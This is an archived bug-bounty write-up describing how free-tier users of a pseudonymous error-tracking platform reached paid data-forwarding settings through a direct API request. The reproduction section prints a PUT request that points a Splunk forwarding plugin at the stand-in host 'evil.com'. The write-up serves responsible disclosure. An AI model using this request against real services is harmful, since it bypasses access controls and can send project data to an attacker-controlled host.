# How I Earned $469 Bounty

- **Source URL:** https://medium.com/@bilalresearcher/how-i-earned-469-bounty-bypassing-plan-restriction-6c215221b6f6?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20240817205244/https://medium.com/@bilalresearcher/how-i-earned-469-bounty-bypassing-plan-restriction-6c215221b6f6
- **Fetched:** 2026-12-25
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/6995 (id 6995)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# How I Earned $469 Bounty: Bypassing Plan Restriction

**Hi Everyone,** Today, I’m excited to share insights into a security vulnerability I uncovered in ExamenTry (a pseudonym for confidentiality), which allowed free-tier users to access data forwarding settings typically restricted to higher subscription plans. This discovery earned me a $469 bounty.

*Understanding the Target: ExamenTry*


ExamenTry is a renowned platform for error tracking and monitoring, crucial for developers to maintain application stability and performance.

*The Flaw*


Normally, access to data forwarding settings on ExamenTry requires a subscription to higher-tier plans. However, I identified a flaw that allowed free-tier users to bypass this restriction. By manipulating the project’s settings through a crafted API request, users could gain unauthorized access to features intended for paying subscribers.

# Steps To Reproduce

1. Log in with a free-tier account on ExamenTry.
2. Accessing the data forwarding setting require paid trail if we go though U.I but
3. Access the data forwarding settings for a project using the following link or API request bypass the restrictions :
4. Because sometimes coders restrict the paid feature through U.I they thing if user doesn’t have U.I Access or we are not showing the feature on U.I dashboard how they can access that feature.
5. So in examtry i crafted the URL and API which allow me to access the data forwarding

```
PUT /api/0/projects/dd-0n/nodecf/plugins/splunk/ HTTP/2
Host: us.examentry.io
...
{"instance":"https://evil.com","index":"mains","source":"examentry","token":"fdvfdvdfsvdfvdf"}
```
- By using the above url or api the free-tier user gains unauthorized access to the data forwarding settings.

*Impact*


This vulnerability poses a significant risk as it allows free-tier users to access features restricted to higher subscription levels. This can lead to unauthorized data exposure and potential misuse, impacting the confidentiality and integrity of the system.

*Response and Reward*


Upon reporting the issue, the ExamenTry security team promptly acknowledged and triaged the vulnerability. Paid me 469$ in Bounty.

*Takeaway*


This discovery underscores the critical importance of robust access controls and thorough security testing in software applications. Even seemingly minor misconfigurations can lead to significant security vulnerabilities.

*Support and Follow*


If you found this write-up insightful, please leave a clap and share your feedback in the comments. Follow me for more exciting findings and cybersecurity tips!

**Find me on Twitter**: @[bilalresearcher](https://x.com/bilalresearcher)
